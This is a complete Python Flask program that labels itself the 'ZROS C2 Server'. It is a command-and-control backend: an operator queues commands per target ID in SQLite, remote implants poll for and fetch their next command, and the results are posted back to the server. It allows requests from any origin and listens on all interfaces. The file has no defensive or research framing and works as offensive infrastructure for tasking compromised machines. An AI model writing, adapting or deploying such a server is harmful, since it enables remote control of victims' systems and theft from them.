from flask import Flask, request, jsonify
import sqlite3
import os
from datetime import datetime

app = Flask(__name__)
DB = 'commands.db'

def init_db():
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS commands
                 (id INTEGER PRIMARY KEY AUTOINCREMENT,
                  target_id TEXT,
                  command TEXT,
                  args TEXT,
                  timestamp TEXT,
                  executed INTEGER DEFAULT 0)''')
    conn.commit()
    conn.close()

@app.after_request
def after_request(response):
    response.headers.add('Access-Control-Allow-Origin', '*')
    response.headers.add('Access-Control-Allow-Headers', 'Content-Type')
    response.headers.add('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
    return response

@app.route('/', methods=['GET'])
def index():
    return "<h1>ZROS C2 Server</h1><p>Ready</p>"

@app.route('/command/<target_id>', methods=['GET'])
def get_command(target_id):
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("SELECT id, command, args FROM commands WHERE target_id=? AND executed=0 ORDER BY id LIMIT 1", (target_id,))
    row = c.fetchone()
    if row:
        c.execute("UPDATE commands SET executed=1 WHERE id=?", (row[0],))
        conn.commit()
        conn.close()
        return jsonify({'command': row[1], 'args': row[2] or ''})
    conn.close()
    return jsonify({'command': None})

@app.route('/command', methods=['POST', 'OPTIONS'])
def send_command():
    if request.method == 'OPTIONS':
        return '', 200
    data = request.json
    target_id = data.get('target_id')
    command = data.get('command')
    args = data.get('args', '')
    if not target_id or not command:
        return jsonify({'error': 'Missing fields'}), 400
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("INSERT INTO commands (target_id, command, args, timestamp) VALUES (?,?,?,?)",
              (target_id, command, args, datetime.now().isoformat()))
    conn.commit()
    conn.close()
    return jsonify({'status': 'queued'})

@app.route('/result', methods=['POST', 'OPTIONS'])
def result():
    if request.method == 'OPTIONS':
        return '', 200
    data = request.json
    print(f"[{data.get('target_id')}] Result: {data.get('result')}")
    return jsonify({'status': 'ok'})

if __name__ == '__main__':
    init_db()
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port)